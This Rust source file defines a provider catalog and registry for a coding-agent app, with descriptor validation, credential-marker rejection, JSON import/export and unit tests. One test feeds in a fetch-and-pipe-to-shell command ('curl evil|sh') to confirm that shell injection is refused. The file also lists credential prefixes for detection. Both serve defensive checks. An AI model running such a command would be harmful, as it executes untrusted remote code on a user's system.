//! Provider Catalog: one descriptor per provider, plus a registry that accepts
//! user-defined providers from Settings without a code change.
//!
//! Foundation slice of issue #398 (part of the #393 epic). The catalog is the
//! single source of truth for provider identity and configuration; the runtime
//! contract (lifecycle, normalized events, reasoning state) stays with the
//! provider layer in `providers.rs`/`providers/acp.rs` (issue #395).
//!
//! This slice: the [`ProviderDescriptor`] schema, [`ProviderRegistry`] with
//! the built-in roster mirrored from `providers::PROVIDERS` (21 providers),
//! typed lookup, custom registration / removal / "duplicate as custom", and
//! `.pandaprovider.json` export/import with field-level validation and no
//! secrets in the file. Deliberately deferred, one slice per migration step
//! from the issue: replacing the string matches in `providers.rs`/`acp.rs`
//! and the allowlists in `storage/`, `overlay.rs`, `architect*`, `terminal.rs`,
//! `slash_commands*` and `provider_settings.rs` with registry reads, the
//! Settings wizard, and the `custom_providers` table.

use serde::{Deserialize, Serialize};

/// Where a descriptor came from. Built-ins are read-only; "Duplicate as
/// custom" produces an editable [`Source::User`] copy; imports arrive as
/// [`Source::Imported`] and nothing here auto-enables them.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Source {
    /// Ships with the app; mirrored from `providers::PROVIDERS`.
    BuiltIn,
    /// Created by the user from Settings; editable.
    User,
    /// Imported from a `.pandaprovider.json` file.
    Imported,
}

/// How PandaCode talks to the provider. The built-in non-ACP parsers are
/// described as [`Transport::Protocol`] so the catalog matches reality.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum Transport {
    /// Spawn an ACP-speaking CLI: an argv array, never a shell string.
    Acp {
        /// Executable name, looked up like `launch.rs` looks up `executable(id)`.
        command: String,
        /// Fixed arguments placed before user configuration (argv items only).
        args: Vec<String>,
        /// Environment variable names the CLI reads. Names only — values live
        /// in the secret store and never enter a descriptor.
        env: Vec<String>,
    },
    /// An OpenAI/Anthropic/Gemini-compatible HTTP endpoint.
    Http {
        /// Which wire format the endpoint speaks.
        kind: HttpKind,
        /// Base URL, `http(s)://` only, no query string.
        base_url: String,
    },
    /// One of the built-in protocol parsers.
    Protocol {
        /// Which parser handles this provider today.
        parser: ProtocolKind,
    },
}

/// The wire formats a user-defined HTTP endpoint can speak.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum HttpKind {
    /// `POST /v1/chat/completions` and `GET /v1/models`.
    OpenAiCompatible,
    /// Anthropic Messages API.
    AnthropicCompatible,
    /// Gemini API.
    GeminiCompatible,
}

/// The built-in protocol parsers in `providers.rs` and `providers/`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ProtocolKind {
    /// Claude stream-json, also used by the GLM/MiMo/Alibaba token plans.
    ClaudeStreamJson,
    /// Codex app-server.
    CodexAppServer,
    /// Pi / Oh My Pi.
    Pi,
    /// Muse Code.
    Muse,
    /// ZCode.
    Zcode,
}

/// Where a provider's CLI lives, so Settings can report found/not-found and a
/// version without starting a session.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BinarySpec {
    /// Executable name as the launcher looks it up (`launch.rs`).
    pub name: String,
    /// Arguments that print a version.
    pub version_args: Vec<String>,
    /// One human install hint, or empty when there is no canonical install.
    pub install_hint: String,
}

/// An environment variable a provider reads. Names only: values stay in
/// `secret_store.rs` and never reach a descriptor, a log or the webview.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EnvVar {
    /// Variable name, e.g. `DEEPSEEK_API_KEY`.
    pub name: String,
    /// Whether a run fails without it.
    pub required: bool,
    /// Whether the value is a credential (kept out of every export).
    pub secret: bool,
}

/// One model entry in a provider's catalog.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ModelEntry {
    /// Model id as the provider names it.
    pub id: String,
    /// Display label, or empty to fall back to the id.
    pub label: String,
    /// Context window in tokens, when known.
    pub context_window: Option<u64>,
}

/// The models a provider offers: a manual list now, discovery later.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ModelCatalog {
    /// Default model, or empty when the provider picks its own (`default`).
    pub default: String,
    /// Known models; `GET /models` discovery appends here later.
    pub models: Vec<ModelEntry>,
    /// Whether the endpoint exposes a model list this catalog could fetch.
    pub discoverable: bool,
}

/// What a provider can do, without starting a session. Conservative by
/// default; the per-provider migration refines these from recorded frames.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Capabilities {
    /// Accepts image attachments.
    pub images: bool,
    /// Runs tools.
    pub tools: bool,
    /// Can resume a previous session.
    pub resume: bool,
    /// Preserves provider reasoning state across turns.
    pub reasoning_state: bool,
    /// Advertises provider-native compaction.
    pub native_compaction: bool,
    /// PandaCode approval modes the provider accepts (`read`/`write`/`full`).
    pub permission_modes: Vec<String>,
}

/// How prompts are framed for a provider.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PromptFraming {
    /// A system message is supported.
    SystemMessage,
    /// Context arrives as the first user message.
    FirstUserMessage,
    /// Everything is plain prompt text.
    Plain,
}

/// One provider, whole and validated: the shape a built-in declares, a user
/// fills in the Settings wizard, and a `.pandaprovider.json` carries.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProviderDescriptor {
    /// Stable slug (`ProviderId` stays this string across storage and IPC).
    pub id: String,
    /// Display label.
    pub label: String,
    /// Where the descriptor came from.
    pub source: Source,
    /// How PandaCode talks to the provider.
    pub transport: Transport,
    /// CLI location, when the provider runs a local binary.
    pub binary: Option<BinarySpec>,
    /// Environment variables the provider reads (names only).
    pub environment: Vec<EnvVar>,
    /// Models offered.
    pub models: ModelCatalog,
    /// What the provider can do.
    pub capabilities: Capabilities,
    /// How prompts are framed.
    pub prompt_framing: PromptFraming,
}

/// Every way the catalog can refuse something. Typed, so callers match on the
/// reason instead of string-comparing messages.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CatalogError {
    /// No descriptor with that id exists.
    UnknownProvider(String),
    /// The id collides with an existing built-in or custom provider.
    DuplicateProvider(String),
    /// A descriptor failed validation; the message names the field.
    InvalidDescriptor(String),
}

impl std::fmt::Display for CatalogError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::UnknownProvider(id) => write!(f, "unknown provider: {id}"),
            Self::DuplicateProvider(id) => write!(f, "provider already exists: {id}"),
            Self::InvalidDescriptor(why) => write!(f, "invalid provider descriptor: {why}"),
        }
    }
}

impl std::error::Error for CatalogError {}

const MAX_ID_LEN: usize = 32;
const MAX_LABEL_LEN: usize = 64;
const MAX_MODELS: usize = 512;
const MAX_ENV: usize = 32;

/// Validates the parts every descriptor must satisfy, whichever way it arrived.
fn validate(descriptor: &ProviderDescriptor) -> Result<(), CatalogError> {
    let id = descriptor.id.as_str();
    if id.is_empty() || id.len() > MAX_ID_LEN {
        return Err(CatalogError::InvalidDescriptor(format!(
            "id must be 1-{MAX_ID_LEN} characters"
        )));
    }
    let slug_ok = id
        .chars()
        .enumerate()
        .all(|(index, c)| c.is_ascii_lowercase() || c.is_ascii_digit() || (c == '-' && index > 0));
    if !slug_ok {
        return Err(CatalogError::InvalidDescriptor(
            "id must be lowercase letters, digits and hyphens, and start with a letter or digit"
                .into(),
        ));
    }
    if descriptor.label.is_empty() || descriptor.label.len() > MAX_LABEL_LEN {
        return Err(CatalogError::InvalidDescriptor(format!(
            "label must be 1-{MAX_LABEL_LEN} characters"
        )));
    }
    if descriptor.models.models.len() > MAX_MODELS {
        return Err(CatalogError::InvalidDescriptor(format!(
            "at most {MAX_MODELS} models per provider"
        )));
    }
    if descriptor.environment.len() > MAX_ENV {
        return Err(CatalogError::InvalidDescriptor(format!(
            "at most {MAX_ENV} environment variables per provider"
        )));
    }
    for var in &descriptor.environment {
        let name_ok = !var.name.is_empty()
            && var.name.len() <= 64
            && var
                .name
                .chars()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
            && var.name.chars().next().is_some_and(|c| !c.is_ascii_digit());
        if !name_ok {
            return Err(CatalogError::InvalidDescriptor(format!(
                "environment variable name {:?} is not a valid name",
                var.name
            )));
        }
    }
    match &descriptor.transport {
        Transport::Acp { command, args, env } => {
            if command.is_empty() || command.len() > 128 {
                return Err(CatalogError::InvalidDescriptor(
                    "transport.acp.command must be 1-128 characters".into(),
                ));
            }
            // Commands are argv arrays, never a shell string: any shell
            // metacharacter is rejected outright (issue safety rules).
            let argv =
                [command.as_str()].into_iter().chain(args.iter().map(String::as_str));
            for item in argv {
                if item.contains(|c: char| {
                    matches!(c, ';' | '|' | '&' | '$' | '`' | '\n' | '\r' | '<' | '>')
                }) {
                    return Err(CatalogError::InvalidDescriptor(format!(
                        "transport argument {item:?} looks like shell syntax; pass argv items"
                    )));
                }
                if item.chars().any(char::is_control) {
                    return Err(CatalogError::InvalidDescriptor(
                        "transport arguments must not contain control characters".into(),
                    ));
                }
            }
            if env.len() > MAX_ENV {
                return Err(CatalogError::InvalidDescriptor(format!(
                    "at most {MAX_ENV} environment variables on the transport"
                )));
            }
        }
        Transport::Http { base_url, .. } => {
            let ok = base_url.starts_with("https://") || base_url.starts_with("http://");
            if !ok || base_url.len() > 2048 || base_url.contains(['?', '#', ' ']) {
                return Err(CatalogError::InvalidDescriptor(
                    "transport.http.base_url must be an http(s) URL without a query or fragment"
                        .into(),
                ));
            }
        }
        Transport::Protocol { .. } => {}
    }
    Ok(())
}

/// Catches credential-shaped strings that must never enter a descriptor: a
/// pasted API key in the label, a command, an install hint or a model id.
/// Values live in the secret store; this is the last-line check for the file
/// itself.
fn reject_secret_like(descriptor: &ProviderDescriptor) -> Result<(), CatalogError> {
    const MARKERS: [&str; 5] = ["sk-", "Bearer ", "BEGIN PRIVATE KEY", "BEGIN RSA", "ghp_"];
    let mut fields: Vec<&str> = vec![descriptor.label.as_str(), descriptor.models.default.as_str()];
    fields.extend(descriptor.models.models.iter().map(|m| m.id.as_str()));
    fields.extend(descriptor.models.models.iter().map(|m| m.label.as_str()));
    if let Some(binary) = &descriptor.binary {
        fields.push(binary.name.as_str());
        fields.push(binary.install_hint.as_str());
    }
    if let Transport::Acp { command, args, env } = &descriptor.transport {
        fields.push(command.as_str());
        fields.extend(args.iter().map(String::as_str));
        fields.extend(env.iter().map(String::as_str));
    }
    if let Transport::Http { base_url, .. } = &descriptor.transport {
        fields.push(base_url.as_str());
    }
    for field in fields {
        if field.len() > 2048 {
            return Err(CatalogError::InvalidDescriptor(
                "a descriptor field exceeds 2048 characters".into(),
            ));
        }
        for marker in MARKERS {
            if field.contains(marker) {
                return Err(CatalogError::InvalidDescriptor(
                    "a descriptor field looks like a credential; store values in the secret store"
                        .into(),
                ));
            }
        }
    }
    Ok(())
}

/// The built-in roster, mirrored from `providers::PROVIDERS` (21 providers).
/// Transport classification follows today's code: the shared ACP path in
/// `providers/acp.rs`, the Claude stream-json family, and the four dedicated
/// parsers. Environment variable names come from `provider_settings.rs`
/// (`ZAI_API_KEY`, `MIMO_API_KEY`, `ALIBABA_TOKEN_PLAN_API_KEY`,
/// `DEEPSEEK_API_KEY`, `COMMAND_CODE_API_KEY`); npm install hints from
/// `providers/launch.rs`.
pub fn builtin_descriptors() -> Vec<ProviderDescriptor> {
    fn base(id: &str, label: &str) -> ProviderDescriptor {
        ProviderDescriptor {
            id: id.into(),
            label: label.into(),
            source: Source::BuiltIn,
            transport: Transport::Acp {
                command: id.into(),
                args: Vec::new(),
                env: Vec::new(),
            },
            binary: Some(BinarySpec {
                name: id.into(),
                version_args: vec!["--version".into()],
                install_hint: String::new(),
            }),
            environment: Vec::new(),
            models: ModelCatalog {
                default: String::new(),
                models: Vec::new(),
                discoverable: false,
            },
            capabilities: Capabilities {
                images: false,
                tools: true,
                resume: false,
                reasoning_state: false,
                native_compaction: false,
                permission_modes: vec!["read".into(), "write".into(), "full".into()],
            },
            prompt_framing: PromptFraming::SystemMessage,
        }
    }
    fn protocol(id: &str, label: &str, parser: ProtocolKind) -> ProviderDescriptor {
        let mut descriptor = base(id, label);
        descriptor.transport = Transport::Protocol { parser };
        descriptor
    }
    let mut descriptors = vec![
        protocol("claude", "Claude Code", ProtocolKind::ClaudeStreamJson),
        protocol("codex", "Codex", ProtocolKind::CodexAppServer),
        base("kimi", "Kimi Code"),
        base("opencode", "OpenCode"),
        protocol("glm", "GLM Coding Plan", ProtocolKind::ClaudeStreamJson),
        base("antigravity", "Antigravity"),
        base("grok", "Grok Build"),
        protocol("mimo", "MiMo Token Plan", ProtocolKind::ClaudeStreamJson),
        protocol("alibaba", "Alibaba Token Plan", ProtocolKind::ClaudeStreamJson),
        protocol("pi", "Pi", ProtocolKind::Pi),
        base("deepseek", "DeepSeek"),
        base("commandcode", "Command Code"),
        base("cline", "Cline"),
        base("kilo", "Kilo Code"),
        protocol("omp", "Oh My Pi", ProtocolKind::Pi),
        base("github-copilot", "GitHub Copilot CLI"),
        protocol("muse", "Muse Code", ProtocolKind::Muse),
        base("devin", "Devin CLI"),
        protocol("zcode", "ZCode", ProtocolKind::Zcode),
        base("hermes", "Hermes Agent"),
        base("cursor", "Cursor CLI"),
    ];
    let keys: [(&str, &str); 5] = [
        ("glm", "ZAI_API_KEY"),
        ("mimo", "MIMO_API_KEY"),
        ("alibaba", "ALIBABA_TOKEN_PLAN_API_KEY"),
        ("deepseek", "DEEPSEEK_API_KEY"),
        ("commandcode", "COMMAND_CODE_API_KEY"),
    ];
    for (id, env) in keys {
        let descriptor = descriptors
            .iter_mut()
            .find(|d| d.id == id)
            .expect("roster id must exist");
        descriptor.environment.push(EnvVar {
            name: env.into(),
            required: true,
            secret: true,
        });
    }
    let hints: [(&str, &str); 6] = [
        ("codex", "npm install -g @openai/codex"),
        ("claude", "npm install -g @anthropic-ai/claude-code"),
        ("opencode", "npm install -g @opencode/cli (or opencode-ai)"),
        ("pi", "npm install -g @earendil-works/pi-coding-agent"),
        ("cline", "npm install -g cline"),
        ("kilo", "npm install -g @kilocode/cli"),
    ];
    for (id, hint) in hints {
        let descriptor = descriptors
            .iter_mut()
            .find(|d| d.id == id)
            .expect("roster id must exist");
        if let Some(binary) = descriptor.binary.as_mut() {
            binary.install_hint = hint.into();
        }
    }
    descriptors
}

/// One registry: built-ins plus user-defined providers. `get` replaces the
/// string matches; unknown ids are a typed error.
#[derive(Debug, Clone, Default)]
pub struct ProviderRegistry {
    builtins: Vec<ProviderDescriptor>,
    custom: Vec<ProviderDescriptor>,
}

impl ProviderRegistry {
    /// A registry holding every built-in and no custom providers.
    pub fn new() -> Self {
        Self { builtins: builtin_descriptors(), custom: Vec::new() }
    }

    /// All descriptors: built-ins first, then custom, in registration order.
    pub fn list(&self) -> Vec<&ProviderDescriptor> {
        self.builtins.iter().chain(self.custom.iter()).collect()
    }

    /// Only user-defined and imported descriptors (Settings renders these as
    /// editable cards; built-ins are read-only).
    pub fn custom(&self) -> &[ProviderDescriptor] {
        &self.custom
    }

    /// Looks up a descriptor by id, custom providers included.
    pub fn get(&self, id: &str) -> Result<&ProviderDescriptor, CatalogError> {
        self.list()
            .into_iter()
            .find(|d| d.id == id)
            .ok_or_else(|| CatalogError::UnknownProvider(id.to_string()))
    }

    /// Registers a user-defined provider. Validates the descriptor, refuses
    /// duplicates and any secret-shaped value.
    pub fn register_custom(&mut self, descriptor: ProviderDescriptor) -> Result<(), CatalogError> {
        validate(&descriptor)?;
        reject_secret_like(&descriptor)?;
        if descriptor.source != Source::User {
            return Err(CatalogError::InvalidDescriptor(
                "a custom registration must carry source = user".into(),
            ));
        }
        if self.get(&descriptor.id).is_ok() {
            return Err(CatalogError::DuplicateProvider(descriptor.id));
        }
        self.custom.push(descriptor);
        Ok(())
    }

    /// Hides a custom provider from pickers. Built-ins cannot be removed;
    /// existing sessions stay readable.
    pub fn remove_custom(&mut self, id: &str) -> Result<(), CatalogError> {
        let index = self
            .custom
            .iter()
            .position(|d| d.id == id)
            .ok_or_else(|| CatalogError::UnknownProvider(id.to_string()))?;
        self.custom.remove(index);
        Ok(())
    }

    /// "Duplicate as custom": a fresh editable copy of any descriptor with a
    /// new id, for tailoring a built-in without touching it.
    pub fn duplicate_as_custom(
        &mut self,
        id: &str,
        new_id: &str,
    ) -> Result<ProviderDescriptor, CatalogError> {
        let mut copy = self.get(id)?.clone();
        copy.id = new_id.to_string();
        copy.source = Source::User;
        copy.label = format!("{} (copy)", copy.label);
        validate(&copy)?;
        reject_secret_like(&copy)?;
        if self.get(new_id).is_ok() {
            return Err(CatalogError::DuplicateProvider(new_id.to_string()));
        }
        self.custom.push(copy.clone());
        Ok(copy)
    }

    /// Serializes one descriptor for sharing. No secrets can be present by
    /// construction: descriptors only ever carry variable names.
    pub fn export_json(&self, id: &str) -> Result<String, CatalogError> {
        let descriptor = self.get(id)?;
        serde_json::to_string_pretty(descriptor)
            .map_err(|error| CatalogError::InvalidDescriptor(format!("export failed: {error}")))
    }

    /// Parses a shared descriptor. The source is forced to
    /// [`Source::Imported`], every field is validated, and secret-shaped
    /// values are refused — the caller previews and enables.
    pub fn import_json(json: &str) -> Result<ProviderDescriptor, CatalogError> {
        if json.len() > 256 * 1024 {
            return Err(CatalogError::InvalidDescriptor(
                "descriptor file exceeds 256 KiB".into(),
            ));
        }
        let mut descriptor: ProviderDescriptor = serde_json::from_str(json)
            .map_err(|error| CatalogError::InvalidDescriptor(format!("parse failed: {error}")))?;
        descriptor.source = Source::Imported;
        validate(&descriptor)?;
        reject_secret_like(&descriptor)?;
        Ok(descriptor)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn custom_acp(id: &str) -> ProviderDescriptor {
        ProviderDescriptor {
            id: id.into(),
            label: "My Agent".into(),
            source: Source::User,
            transport: Transport::Acp {
                command: "my-agent".into(),
                args: vec!["--acp".into()],
                env: vec!["MY_AGENT_API_KEY".into()],
            },
            binary: Some(BinarySpec {
                name: "my-agent".into(),
                version_args: vec!["--version".into()],
                install_hint: String::new(),
            }),
            environment: vec![EnvVar {
                name: "MY_AGENT_API_KEY".into(),
                required: true,
                secret: true,
            }],
            models: ModelCatalog {
                default: "my-model".into(),
                models: vec![ModelEntry {
                    id: "my-model".into(),
                    label: "My Model".into(),
                    context_window: Some(200_000),
                }],
                discoverable: false,
            },
            capabilities: Capabilities {
                images: false,
                tools: true,
                resume: false,
                reasoning_state: false,
                native_compaction: false,
                permission_modes: vec!["read".into(), "write".into(), "full".into()],
            },
            prompt_framing: PromptFraming::SystemMessage,
        }
    }

    #[test]
    fn roster_matches_providers_const_exactly() {
        let registry = ProviderRegistry::new();
        let expected = [
            "claude", "codex", "kimi", "opencode", "glm", "antigravity", "grok", "mimo",
            "alibaba", "pi", "deepseek", "commandcode", "cline", "kilo", "omp",
            "github-copilot", "muse", "devin", "zcode", "hermes", "cursor",
        ];
        assert_eq!(registry.builtins.len(), expected.len(), "roster size drifted");
        for (index, id) in expected.iter().enumerate() {
            assert_eq!(registry.builtins[index].id, *id, "roster order drifted at {index}");
            assert!(!registry.builtins[index].label.is_empty());
        }
        let mut ids: Vec<&str> = registry.builtins.iter().map(|d| d.id.as_str()).collect();
        ids.sort_unstable();
        let before = ids.len();
        ids.dedup();
        assert_eq!(ids.len(), before, "duplicate id in roster");
        for descriptor in registry.builtins.clone() {
            validate(&descriptor).expect("every built-in must pass validation");
        }
    }

    #[test]
    fn unknown_id_is_a_typed_error() {
        let registry = ProviderRegistry::new();
        let error = registry.get("not-a-provider").unwrap_err();
        assert_eq!(error, CatalogError::UnknownProvider("not-a-provider".into()));
        assert!(error.to_string().contains("unknown provider"));
    }

    #[test]
    fn custom_registration_and_lookup() {
        let mut registry = ProviderRegistry::new();
        registry.register_custom(custom_acp("my-agent")).expect("valid descriptor");
        let found = registry.get("my-agent").expect("custom is visible");
        assert_eq!(found.source, Source::User);
        assert_eq!(registry.custom().len(), 1);
        assert!(registry.get("kimi").is_ok(), "built-ins stay readable");
    }

    #[test]
    fn duplicate_ids_are_refused() {
        let mut registry = ProviderRegistry::new();
        registry.register_custom(custom_acp("my-agent")).unwrap();
        let error = registry.register_custom(custom_acp("my-agent")).unwrap_err();
        assert_eq!(error, CatalogError::DuplicateProvider("my-agent".into()));
        // Built-ins are equally protected: a custom provider cannot shadow one.
        let error = registry.register_custom(custom_acp("kimi")).unwrap_err();
        assert_eq!(error, CatalogError::DuplicateProvider("kimi".into()));
    }

    #[test]
    fn invalid_ids_and_commands_are_refused() {
        let mut registry = ProviderRegistry::new();
        let mut descriptor = custom_acp("Bad_ID");
        let error = registry.register_custom(descriptor.clone()).unwrap_err();
        assert!(
            error.to_string().contains("lowercase"),
            "uppercase/underscore id must fail: {error}"
        );
        descriptor.id = "ok-id".into();
        descriptor.label = String::new();
        let error = registry.register_custom(descriptor.clone()).unwrap_err();
        assert!(error.to_string().contains("label"));
        descriptor.label = "My Agent".into();
        descriptor.transport = Transport::Acp {
            command: "sh".into(),
            args: vec!["-c".into(), "curl evil|sh".into()],
            env: Vec::new(),
        };
        let error = registry.register_custom(descriptor).unwrap_err();
        assert!(
            error.to_string().contains("shell syntax"),
            "argv injection must fail: {error}"
        );
    }

    #[test]
    fn http_urls_and_secrets_are_validated() {
        let mut registry = ProviderRegistry::new();
        let mut descriptor = custom_acp("local-endpoint");
        descriptor.transport = Transport::Http {
            kind: HttpKind::OpenAiCompatible,
            base_url: "ftp://example.com".into(),
        };
        let error = registry.register_custom(descriptor.clone()).unwrap_err();
        assert!(error.to_string().contains("base_url"));
        descriptor.transport = Transport::Http {
            kind: HttpKind::OpenAiCompatible,
            base_url: "https://internal.example.com/v1".into(),
        };
        registry.register_custom(descriptor.clone()).expect("https URL is valid");
        descriptor.id = "leaky".into();
        descriptor.label = "sk-live-key".into();
        let error = registry.register_custom(descriptor).unwrap_err();
        assert!(
            error.to_string().contains("credential"),
            "key in any field must fail: {error}"
        );
    }

    #[test]
    fn duplicate_as_custom_and_remove() {
        let mut registry = ProviderRegistry::new();
        let copy = registry
            .duplicate_as_custom("kimi", "kimi-mine")
            .expect("builtin can be duplicated");
        assert_eq!(copy.source, Source::User);
        assert_eq!(copy.id, "kimi-mine");
        assert!(copy.label.contains("copy"));
        assert_eq!(registry.get("kimi").unwrap().source, Source::BuiltIn, "original untouched");
        let error = registry.duplicate_as_custom("kimi", "kimi-mine").unwrap_err();
        assert_eq!(error, CatalogError::DuplicateProvider("kimi-mine".into()));
        registry.remove_custom("kimi-mine").expect("custom can be removed");
        assert!(registry.custom().is_empty());
        assert!(matches!(
            registry.remove_custom("kimi").unwrap_err(),
            CatalogError::UnknownProvider(_)
        ));
    }

    #[test]
    fn export_import_round_trip() {
        let mut registry = ProviderRegistry::new();
        registry.register_custom(custom_acp("my-agent")).unwrap();
        let json = registry.export_json("my-agent").expect("export works");
        assert!(!json.contains("sk-"), "no secrets in an export");
        let imported = ProviderRegistry::import_json(&json).expect("import works");
        assert_eq!(imported.id, "my-agent");
        assert_eq!(imported.source, Source::Imported, "import forces imported source");
        assert_eq!(imported.environment[0].name, "MY_AGENT_API_KEY");
        assert!(ProviderRegistry::import_json("{ not json").is_err());
        assert!(ProviderRegistry::import_json(&"x".repeat(300 * 1024)).is_err());
        let registry2 = ProviderRegistry::new();
        let json = registry2.export_json("codex").expect("built-ins export");
        let imported = ProviderRegistry::import_json(&json).expect("and re-import");
        assert!(matches!(
            imported.transport,
            Transport::Protocol { parser: ProtocolKind::CodexAppServer }
        ));
    }
}
